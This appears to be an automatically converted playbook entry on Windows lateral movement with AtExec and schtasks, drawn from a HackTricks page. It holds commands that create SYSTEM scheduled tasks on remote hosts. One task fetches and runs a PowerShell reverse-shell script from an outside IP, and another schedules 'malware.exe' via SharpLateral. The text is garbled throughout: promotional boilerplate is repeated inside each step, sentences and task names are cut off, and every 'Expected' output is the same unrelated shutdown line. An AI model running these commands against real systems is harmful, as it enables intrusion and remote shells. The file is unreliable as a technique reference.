---
id: challenge-atexec-schtasksexec-4078ff
name: AtExec / SchtasksExec
description: Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.
category: misc
triggers: [atexec schtasksexec, general, unknown, atexec, schtasksexec]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-fe582b954358
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# AtExec / SchtasksExec

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-fe582b954358.json` (`TECH-28627B040B07C4BC`)
**Source validation:** `imported`

## When to use

- AtExec / SchtasksExec
- general
- Unknown

## Steps

### 1. How Does it works

At allows to schedule tasks in hosts where you know username/(password/Hash). So, you can use it to execute commands in other hosts and get the output. Using schtasks you need first to create the task and then call it: {% code overflow="wrap" %} {% code overflow="wrap" %} You can also use SharpLateral: {% code overflow="wrap" %} More information about the use of schtasks with silver tickets here. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to supp

```bash
schtasks /create /n  /tr C:\path\executable.exe /sc once /st 00:00 /S  /RU System
schtasks /run /tn  /S
```

**Expected:** At \\victim 11:00:00PM shutdown -r

### 2. How Does it works (command 2)

At allows to schedule tasks in hosts where you know username/(password/Hash). So, you can use it to execute commands in other hosts and get the output. Using schtasks you need first to create the task and then call it: {% code overflow="wrap" %} {% code overflow="wrap" %} You can also use SharpLateral: {% code overflow="wrap" %} More information about the use of schtasks with silver tickets here. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to supp

```bash
schtasks /create /S dcorp-dc.domain.local /SC Weekely /RU "NT Authority\SYSTEM" /TN "MyNewtask" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.X/InvokePowerShellTcp.ps1''')'"
schtasks /run /tn "MyNewtask" /S dcorp-dc.domain.local
```

**Expected:** At \\victim 11:00:00PM shutdown -r

### 3. How Does it works (command 3)

At allows to schedule tasks in hosts where you know username/(password/Hash). So, you can use it to execute commands in other hosts and get the output. Using schtasks you need first to create the task and then call it: {% code overflow="wrap" %} {% code overflow="wrap" %} You can also use SharpLateral: {% code overflow="wrap" %} More information about the use of schtasks with silver tickets here. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to supp

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

**Expected:** At \\victim 11:00:00PM shutdown -r

## Placeholders to review

`SYSTEM`, `HOSTNAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
